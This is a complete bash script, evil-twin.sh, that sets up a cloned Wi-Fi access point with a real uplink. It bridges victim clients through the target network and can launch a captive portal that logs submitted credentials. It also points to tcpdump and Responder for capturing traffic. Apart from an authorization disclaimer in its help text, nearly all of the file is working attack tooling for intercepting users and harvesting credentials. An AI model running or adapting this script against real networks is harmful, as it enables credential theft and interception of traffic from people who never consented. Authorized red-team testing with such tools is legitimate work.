#!/bin/bash
set -euo pipefail
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
# evil-twin.sh - orchestrated clone AP with real uplink via net-ctl ap+sta
# (for authorized phishing / red-team simulations only).

SCRIPT_PATH="$(readlink -f "$0")"
TOOLS_DIR="$(dirname "$SCRIPT_PATH")"
LOGS_DIR="$TOOLS_DIR/logs"
STATE_FILE="$LOGS_DIR/evil-twin.state"
BACKUP="$LOGS_DIR/net-ctl.conf.bak"
DEFAULT_PIDFILE="$LOGS_DIR/portal.pid"
HOSTAPD_LOG="/run/net-ctl/hostapd.log"
REAL_USER="${SUDO_USER:-${USER:-$(id -un)}}"
NET_CTL="/usr/local/bin/net-ctl.sh"
if [ ! -x "$NET_CTL" ]; then
    NET_CTL="$(command -v net-ctl.sh 2>/dev/null || true)"
fi

usage() {
    cat <<'EOF'
evil-twin.sh - clone an SSID with a real uplink (AP+STA) for authorized tests

USAGE
  evil-twin.sh <clone-ssid> <clone-pass> <target-ssid> <target-pass>
               [channel] [--portal [port]]
  evil-twin.sh --restore
  evil-twin.sh --status
  evil-twin.sh --help

DESCRIPTION
  Starts a clone access point (hostapd on uap0, bridged into br0) while
  wlan0 connects to the target network as a station, using net-ctl's
  ap+sta mode. Clients of the clone AP get 172.16.0.x addresses through
  br0 and are NATed through the target uplink if the target allows it.

  Before changing anything it:
    * saves /etc/net-ctl.conf to logs/net-ctl.conf.bak
    * records the previous WIFI_MODE and SSIDs in logs/evil-twin.state
  Then it:
    * updates /etc/net-ctl.conf with the target STA and clone AP settings
    * runs net-ctl.sh wifi ap+sta (a single driver reload)
  If --portal is given, it also starts captive-portal.sh in the
  background on port 80 (or the optional port) and reports its pidfile.

OPTIONS
  --portal [port]  Also launch captive-portal.sh --background on port
                   (default 80). Put the optional channel before --portal.
  --restore        Stop the portal (best effort), restore /etc/net-ctl.conf
                   from logs/net-ctl.conf.bak, run net-ctl.sh repair, apply
                   the restored WIFI_MODE, and remove the state file.
  --status         Show the state file, portal PID/alive status,
                   net-ctl.sh status and the hostapd log tail.
  -h, --help       Show this help and exit

EXAMPLES
  evil-twin.sh CoffeeShop GuestPass123 "TargetWiFi" 'TargetPass' 6
  evil-twin.sh CoffeeShop GuestPass123 "TargetWiFi" 'TargetPass' --portal 80
  evil-twin.sh --status
  evil-twin.sh --restore

CAVEATS
  * wcn36xx has a single 2.4 GHz radio: AP and STA must share one
    channel, and the AP channel follows the target STA link. The channel
    argument is saved via net-ctl but may not be the effective channel.
  * The target credentials are written to root-only /etc/net-ctl.conf
    (mode 0600) until --restore puts the saved backup back.
  * If the target STA fails, the clone AP will not have an uplink; run
    evil-twin.sh --restore to return to the original configuration.
  * Only one session can be active at a time (a state file blocks a new
    run until --restore has completed).
  * No frame injection is possible with wcn36xx; observations are
    passive (tcpdump on uap0, optional responder/captive portal).
  * Logs/pcaps may contain credentials; handle and delete them safely.

AUTHORIZATION
  ONLY use this against networks you own or have explicit written
  authorization to test, as part of an approved engagement. Cloning an
  SSID or collecting credentials from users without authorization is
  illegal and unethical.
EOF
}

die() {
    echo "evil-twin.sh: $*" >&2
    exit 1
}

sh_quote() {
    printf "'%s'" "$(printf '%s' "$1" | sed "s/'/'\\\\''/g")"
}

read_conf_value_sudo() {
    local key="$1" line val
    line="$(sudo grep -m1 "^${key}=" /etc/net-ctl.conf 2>/dev/null || true)"
    [ -n "$line" ] || return 0
    val="${line#*=}"
    val="$(printf '%s\n' "$val" | sed -e "s/^'//" -e "s/'$//" -e 's/^"//' -e 's/"$//')"
    printf '%s' "$val"
}

read_kv_file() {
    local file="$1" key="$2" line val
    [ -r "$file" ] || return 0
    line="$(grep -m1 "^${key}=" "$file" 2>/dev/null || true)"
    [ -n "$line" ] || return 0
    val="${line#*=}"
    case "$val" in
        \'*)
            val="${val#\'}"
            val="${val%\'}"
            ;;
        \"*)
            val="${val#\"}"
            val="${val%\"}"
            ;;
    esac
    printf '%s' "$val"
}

conf_set_key() {
    local file="$1" key="$2" val="$3" out
    out="$(mktemp)"
    KEY="$key" VAL="$val" awk '
        BEGIN { k = ENVIRON["KEY"]; v = ENVIRON["VAL"]; found = 0 }
        index($0, k "=") == 1 { print k "=" v; found = 1; next }
        { print }
        END { if (!found) print k "=" v }
    ' "$file" > "$out"
    mv "$out" "$file"
}

ensure_logs_writable() {
    mkdir -p "$LOGS_DIR"
    if [ "$(id -u)" -eq 0 ]; then
        chown "$REAL_USER": "$LOGS_DIR" 2>/dev/null || true
    fi
    if [ ! -w "$LOGS_DIR" ]; then
        echo "Error: log directory is not writable: $LOGS_DIR" >&2
        echo "Fix ownership/permissions (e.g. sudo chown -R $REAL_USER: $TOOLS_DIR/logs)." >&2
        exit 1
    fi
}

chown_if_root() {
    if [ "$(id -u)" -eq 0 ] && [ -e "$1" ]; then
        chown "$REAL_USER": "$1" 2>/dev/null || true
    fi
}

pid_alive() {
    local pid="$1"
    [ -n "$pid" ] || return 1
    if kill -0 "$pid" 2>/dev/null; then
        return 0
    fi
    if sudo -n kill -0 "$pid" 2>/dev/null; then
        return 0
    fi
    return 1
}

portal_pidfile_for_state() {
    local pf="$DEFAULT_PIDFILE"
    if [ -f "$STATE_FILE" ]; then
        local sp
        sp="$(read_kv_file "$STATE_FILE" PORTAL_PIDFILE || true)"
        if [ -n "$sp" ]; then
            pf="$sp"
        fi
    fi
    printf '%s' "$pf"
}

stop_portal_best_effort() {
    local pidfile="$1" pid
    if [ ! -f "$pidfile" ]; then
        echo "Portal     : no pidfile at $pidfile (not running or not started)."
        return 0
    fi
    pid="$(cat "$pidfile" 2>/dev/null | tr -dc '0-9' || true)"
    if [ -z "$pid" ]; then
        echo "Portal     : pidfile $pidfile is empty; removing it."
        rm -f "$pidfile" 2>/dev/null || sudo rm -f "$pidfile" 2>/dev/null || true
        return 0
    fi
    if ! pid_alive "$pid"; then
        echo "Portal     : pid $pid from $pidfile is not running (stale pidfile); removing it."
        rm -f "$pidfile" 2>/dev/null || sudo rm -f "$pidfile" 2>/dev/null || true
        return 0
    fi
    echo "Portal     : stopping pid $pid..."
    if ! kill -TERM "$pid" 2>/dev/null; then
        sudo kill -TERM "$pid" 2>/dev/null || true
    fi
    local i=0
    while [ "$i" -lt 25 ] && pid_alive "$pid"; do
        sleep 0.2
        i=$((i + 1))
    done
    if pid_alive "$pid"; then
        echo "Portal     : pid $pid did not stop after SIGTERM; sending SIGKILL." >&2
        if ! kill -KILL "$pid" 2>/dev/null; then
            sudo kill -KILL "$pid" 2>/dev/null || true
        fi
        sleep 0.2
    fi
    if pid_alive "$pid"; then
        echo "Warning: portal pid $pid is still alive." >&2
    else
        echo "Portal     : stopped (pid $pid)."
    fi
    rm -f "$pidfile" 2>/dev/null || sudo rm -f "$pidfile" 2>/dev/null || true
    return 0
}

cmd_start() {
    local clone_ssid="$1" clone_pass="$2" target_ssid="$3" target_pass="$4"
    local channel="$5" portal="$6" portal_port="$7"

    if [ -n "$NET_CTL" ] && [ -x "$NET_CTL" ]; then
        :
    else
        echo "Error: net-ctl.sh not found (expected /usr/local/bin/net-ctl.sh)." >&2
        exit 1
    fi

    if [ "${#clone_pass}" -lt 8 ]; then
        die "clone password must be at least 8 characters (WPA-PSK minimum)"
    fi
    if [ -n "$channel" ]; then
        if ! [[ "$channel" =~ ^[0-9]+$ ]] || [ "$channel" -lt 1 ] || [ "$channel" -gt 13 ]; then
            die "channel must be an integer between 1 and 13 (2.4 GHz)"
        fi
    fi
    local bytes
    bytes="$(printf '%s' "$clone_ssid" | wc -c | tr -d ' ')"
    if [ "$bytes" -gt 32 ]; then
        die "clone SSID is $bytes bytes; 802.11 allows at most 32 bytes"
    fi
    bytes="$(printf '%s' "$target_ssid" | wc -c | tr -d ' ')"
    if [ "$bytes" -gt 32 ]; then
        die "target SSID is $bytes bytes; 802.11 allows at most 32 bytes"
    fi
    if [ -n "$portal_port" ]; then
        if ! [[ "$portal_port" =~ ^[0-9]+$ ]] || [ "$portal_port" -lt 1 ] || [ "$portal_port" -gt 65535 ]; then
            die "--portal port must be an integer between 1 and 65535"
        fi
    fi

    ensure_logs_writable

    if [ -f "$STATE_FILE" ]; then
        echo "Error: a recorded evil-twin session already exists: $STATE_FILE" >&2
        echo "Run 'evil-twin.sh --restore' first before starting another session." >&2
        exit 1
    fi

    echo "Backing up /etc/net-ctl.conf to $BACKUP ..."
    if ! sudo cp /etc/net-ctl.conf "$BACKUP"; then
        echo "Error: could not back up /etc/net-ctl.conf." >&2
        exit 1
    fi
    sudo chown "$REAL_USER": "$BACKUP" 2>/dev/null || true
    sudo chmod 600 "$BACKUP" 2>/dev/null || true
    chmod 600 "$BACKUP" 2>/dev/null || true
    if [ ! -s "$BACKUP" ]; then
        echo "Error: backup file is empty or missing: $BACKUP" >&2
        exit 1
    fi

    local prev_mode
    prev_mode="$(read_kv_file "$BACKUP" WIFI_MODE || true)"
    local portal_pidfile="$DEFAULT_PIDFILE"

    {
        printf "WIFI_MODE=%s\n" "$(sh_quote "$prev_mode")"
        printf "TARGET_SSID=%s\n" "$(sh_quote "$target_ssid")"
        printf "CLONE_SSID=%s\n" "$(sh_quote "$clone_ssid")"
        printf "CHANNEL=%s\n" "$(sh_quote "$channel")"
        printf "PORTAL_PORT=%s\n" "$(sh_quote "$portal_port")"
        printf "PORTAL_PIDFILE=%s\n" "$(sh_quote "$portal_pidfile")"
        printf "BACKUP=%s\n" "$(sh_quote "$BACKUP")"
        printf "STARTED=%s\n" "$(sh_quote "$(date -Is)")"
    } > "$STATE_FILE"
    chmod 600 "$STATE_FILE"
    chown_if_root "$STATE_FILE"
    echo "Saved previous Wi-Fi mode '${prev_mode:-<unknown>}' and session state to $STATE_FILE."

    local clone_channel
    clone_channel="$channel"
    if [ -z "$clone_channel" ]; then
        clone_channel="$(read_kv_file "$BACKUP" WIFI_CHANNEL || true)"
    fi
    [ -n "$clone_channel" ] || clone_channel="6"

    echo
    echo "Step 1/2: writing target STA and clone AP settings to /etc/net-ctl.conf..."
    local conf_tmp
    conf_tmp="$(mktemp)"
    cp "$BACKUP" "$conf_tmp"
    conf_set_key "$conf_tmp" WIFI_MODE "$(sh_quote "ap+sta")"
    conf_set_key "$conf_tmp" WIFI_SSID "$(sh_quote "$clone_ssid")"
    conf_set_key "$conf_tmp" WIFI_PASS "$(sh_quote "$clone_pass")"
    conf_set_key "$conf_tmp" WIFI_CHANNEL "$(sh_quote "$clone_channel")"
    conf_set_key "$conf_tmp" STA_SSID "$(sh_quote "$target_ssid")"
    conf_set_key "$conf_tmp" STA_PASS "$(sh_quote "$target_pass")"
    conf_set_key "$conf_tmp" STA_BSSID "$(sh_quote "")"
    if ! sudo install -m 600 -o root -g root "$conf_tmp" /etc/net-ctl.conf; then
        rm -f "$conf_tmp"
        echo "Error: could not update /etc/net-ctl.conf." >&2
        echo "Run 'evil-twin.sh --restore' to restore the original configuration." >&2
        exit 1
    fi
    rm -f "$conf_tmp"

    echo
    echo "Step 2/2: bringing up target STA + clone AP (ap+sta, single driver reload; may take 30-60s)..."
    if ! "$NET_CTL" wifi ap+sta; then
        echo "Error: net-ctl.sh wifi ap+sta failed." >&2
        echo "The target STA may be unreachable or the credentials may be wrong." >&2
        echo "Run 'evil-twin.sh --restore' to restore the original configuration." >&2
        exit 1
    fi
    if ! sudo iw dev wlan0 link 2>/dev/null | grep -q '^Connected'; then
        echo "Error: target STA verification failed: wlan0 is not connected to '$target_ssid'." >&2
        echo "Run 'evil-twin.sh --restore' to restore the original configuration." >&2
        exit 1
    fi
    echo "Target STA connected: $(sudo iw dev wlan0 link 2>/dev/null | awk '/^Connected/ { print $3; exit }')"

    if ! sudo iw dev uap0 info 2>/dev/null | grep -q 'type AP'; then
        echo "Error: clone AP verification failed: uap0 is not in AP mode." >&2
        echo "Check /run/net-ctl/hostapd.log, or run 'evil-twin.sh --restore' to undo." >&2
        exit 1
    fi
    if ! sudo iw dev wlan0 link 2>/dev/null | grep -q '^Connected'; then
        echo "Error: target STA lost its link while starting the clone AP." >&2
        echo "Run 'evil-twin.sh --restore' to restore the original configuration." >&2
        exit 1
    fi

    echo
    echo "=== net-ctl status ==="
    "$NET_CTL" status || true

    local ap_ch
    ap_ch="$(sudo iw dev uap0 info 2>/dev/null | awk '/channel/ { print $2; exit }' || true)"
    echo
    echo "=== Clone AP active ==="
    echo "  Clone SSID    : $clone_ssid"
    echo "  Clone pass    : $clone_pass"
    echo "  Clone AP iface: uap0 (type AP, bridged into br0)"
    echo "  Effective ch  : ${ap_ch:-unknown} (follows target STA; 2.4 GHz only)"
    echo "  Target STA    : $target_ssid on wlan0"
    echo "  Client LAN    : 172.16.0.0/24 via br0 (gateway/DNS 172.16.0.1)"
    echo "  hostapd log   : $HOSTAPD_LOG"
    echo
    echo "Observation options (passive only; wcn36xx has no injection):"
    echo "  Packet capture: sudo tcpdump -i uap0 -s0 -U -w \"$LOGS_DIR/uap0-$(date +%Y%m%d-%H%M%S).pcap\""
    if [ -x "$TOOLS_DIR/responder-run.sh" ]; then
        echo "  Responder     : $TOOLS_DIR/responder-run.sh --iface uap0"
    elif command -v responder-run.sh >/dev/null 2>&1; then
        echo "  Responder     : responder-run.sh --iface uap0"
    else
        echo "  Responder     : responder-run.sh --iface uap0 (if installed; optional)"
    fi
    echo "  Captive portal: $TOOLS_DIR/captive-portal.sh [port]  (or pass --portal)"
    echo "  Inspect pcap  : sudo tshark -r <file.pcap>"
    echo
    echo "Target credentials (and clone config) are now stored in root-only /etc/net-ctl.conf."
    echo "Original config backup: $BACKUP"
    echo "Restore everything with: evil-twin.sh --restore"

    if [ "$portal" -eq 1 ]; then
        echo
        echo "Starting captive portal on port $portal_port in background..."
        if [ ! -x "$TOOLS_DIR/captive-portal.sh" ]; then
            echo "Error: $TOOLS_DIR/captive-portal.sh not found or not executable." >&2
            echo "The clone AP is active; start the portal manually or run 'evil-twin.sh --restore'." >&2
            exit 1
        fi
        if ! "$TOOLS_DIR/captive-portal.sh" --background --port "$portal_port" \
                --pidfile "$portal_pidfile" --log "$LOGS_DIR/portal.log"; then
            echo "Error: failed to start captive portal." >&2
            echo "The clone AP is active; start the portal manually or run 'evil-twin.sh --restore'." >&2
            exit 1
        fi
        echo "Portal pidfile   : $portal_pidfile"
        echo "Portal submit log: $LOGS_DIR/portal.log (mode 0600; contains credentials)"
        if [ "$portal_port" = "80" ]; then
            echo "Portal URL       : http://172.16.0.1/"
        else
            echo "Portal URL       : http://172.16.0.1:$portal_port/"
        fi
    fi
    return 0
}

cmd_restore() {
    if [ -z "$NET_CTL" ] || [ ! -x "$NET_CTL" ]; then
        echo "Error: net-ctl.sh not found (expected /usr/local/bin/net-ctl.sh)." >&2
        exit 1
    fi
    if [ ! -f "$BACKUP" ]; then
        echo "Error: no backup found at $BACKUP; cannot restore /etc/net-ctl.conf." >&2
        echo "No evil-twin backup exists (or it was removed)." >&2
        exit 1
    fi
    if [ ! -s "$BACKUP" ]; then
        echo "Error: backup file is empty: $BACKUP" >&2
        exit 1
    fi

    local pidfile
    pidfile="$(portal_pidfile_for_state)"
    stop_portal_best_effort "$pidfile"

    echo "Restoring /etc/net-ctl.conf from $BACKUP ..."
    if ! sudo cp "$BACKUP" /etc/net-ctl.conf; then
        echo "Error: could not restore /etc/net-ctl.conf." >&2
        exit 1
    fi
    sudo chmod 600 /etc/net-ctl.conf
    sudo chown root:root /etc/net-ctl.conf 2>/dev/null || true

    echo "Running net-ctl.sh repair..."
    if ! "$NET_CTL" repair; then
        echo "Warning: net-ctl.sh repair reported an error; continuing." >&2
    fi

    local mode
    mode="$(read_kv_file "$BACKUP" WIFI_MODE || true)"
    if [ -z "$mode" ]; then
        mode="$(read_conf_value_sudo WIFI_MODE || true)"
    fi
    if [ -z "$mode" ]; then
        echo "Warning: could not determine the restored WIFI_MODE; not applying a Wi-Fi mode." >&2
        echo "Check /etc/net-ctl.conf and run: sudo $NET_CTL wifi sta" >&2
        rm -f "$STATE_FILE"
        exit 1
    fi

    echo "Applying restored Wi-Fi mode '$mode'..."
    local wifi_rc=0
    "$NET_CTL" wifi "$mode" || wifi_rc=$?
    rm -f "$STATE_FILE"
    if [ "$wifi_rc" -ne 0 ]; then
        echo "Error: failed to apply restored Wi-Fi mode '$mode' (config itself was restored)." >&2
        echo "Retry with: sudo $NET_CTL wifi '$mode'" >&2
        exit 1
    fi
    echo
    echo "Restore complete: /etc/net-ctl.conf restored from backup, portal stopped if running,"
    echo "Wi-Fi mode '$mode' applied, and state file removed."
    echo "Backup kept at $BACKUP."
    return 0
}

cmd_status() {
    echo "=== evil-twin status ==="
    if [ -f "$STATE_FILE" ]; then
        echo "State file : $STATE_FILE"
        sed 's/^/  /' "$STATE_FILE" 2>/dev/null || true
    else
        echo "State file : (none) - no recorded evil-twin session."
    fi
    if [ -f "$BACKUP" ]; then
        echo "Backup     : $BACKUP (present)"
    else
        echo "Backup     : $BACKUP (missing)"
    fi

    local pidfile pid
    pidfile="$(portal_pidfile_for_state)"
    if [ -f "$pidfile" ]; then
        pid="$(cat "$pidfile" 2>/dev/null | tr -dc '0-9' || true)"
        if [ -n "$pid" ] && pid_alive "$pid"; then
            echo "Portal     : RUNNING (pid $pid, pidfile $pidfile)"
        else
            echo "Portal     : not running (stale pidfile $pidfile, pid '${pid:-?}')"
        fi
    else
        echo "Portal     : not running (no pidfile at $pidfile)"
    fi

    echo
    echo "=== net-ctl status ==="
    if [ -n "$NET_CTL" ] && [ -x "$NET_CTL" ]; then
        "$NET_CTL" status || true
    else
        echo "net-ctl.sh not found (expected /usr/local/bin/net-ctl.sh)."
    fi

    echo
    echo "=== hostapd log (last 10 lines) ==="
    if sudo test -f "$HOSTAPD_LOG"; then
        sudo tail -n 10 "$HOSTAPD_LOG" 2>/dev/null || true
    else
        echo "No hostapd log at $HOSTAPD_LOG."
    fi
    return 0
}

if [ "$#" -eq 0 ]; then
    usage >&2
    exit 1
fi

case "$1" in
    -h|--help|help)
        usage
        exit 0
        ;;
    --restore)
        shift
        if [ "$#" -gt 0 ]; then
            die "--restore takes no further arguments"
        fi
        cmd_restore
        exit 0
        ;;
    --status)
        shift
        if [ "$#" -gt 0 ]; then
            die "--status takes no further arguments"
        fi
        cmd_status
        exit 0
        ;;
esac

CLONE_SSID=""
CLONE_PASS=""
TARGET_SSID=""
TARGET_PASS=""
CHANNEL=""
PORTAL=0
PORTAL_PORT=""
POSITIONAL=()

while [ "$#" -gt 0 ]; do
    case "$1" in
        --portal)
            PORTAL=1
            if [ "$#" -ge 2 ] && [[ "$2" =~ ^[0-9]+$ ]]; then
                PORTAL_PORT="$2"
                shift 2
            else
                PORTAL_PORT="80"
                shift
            fi
            ;;
        --portal=*)
            PORTAL=1
            PORTAL_PORT="${1#*=}"
            if [ -z "$PORTAL_PORT" ]; then
                die "--portal= requires a port number"
            fi
            shift
            ;;
        -h|--help)
            usage
            exit 0
            ;;
        --*)
            echo "evil-twin.sh: unknown option: $1" >&2
            echo "Try 'evil-twin.sh --help' for usage." >&2
            exit 1
            ;;
        *)
            POSITIONAL+=("$1")
            shift
            ;;
    esac
done

if [ "${#POSITIONAL[@]}" -lt 4 ] || [ "${#POSITIONAL[@]}" -gt 5 ]; then
    echo "evil-twin.sh: expected <clone-ssid> <clone-pass> <target-ssid> <target-pass> [channel]" >&2
    echo "Try 'evil-twin.sh --help' for usage." >&2
    exit 1
fi

CLONE_SSID="${POSITIONAL[0]}"
CLONE_PASS="${POSITIONAL[1]}"
TARGET_SSID="${POSITIONAL[2]}"
TARGET_PASS="${POSITIONAL[3]}"
if [ "${#POSITIONAL[@]}" -eq 5 ]; then
    CHANNEL="${POSITIONAL[4]}"
fi

[ -n "$CLONE_SSID" ] || die "clone SSID cannot be empty"
[ -n "$CLONE_PASS" ] || die "clone password cannot be empty"
[ -n "$TARGET_SSID" ] || die "target SSID cannot be empty"
[ -n "$TARGET_PASS" ] || die "target password cannot be empty"
if [ "$PORTAL" -eq 1 ]; then
    :
else
    PORTAL_PORT=""
fi

cmd_start "$CLONE_SSID" "$CLONE_PASS" "$TARGET_SSID" "$TARGET_PASS" "$CHANNEL" "$PORTAL" "$PORTAL_PORT"
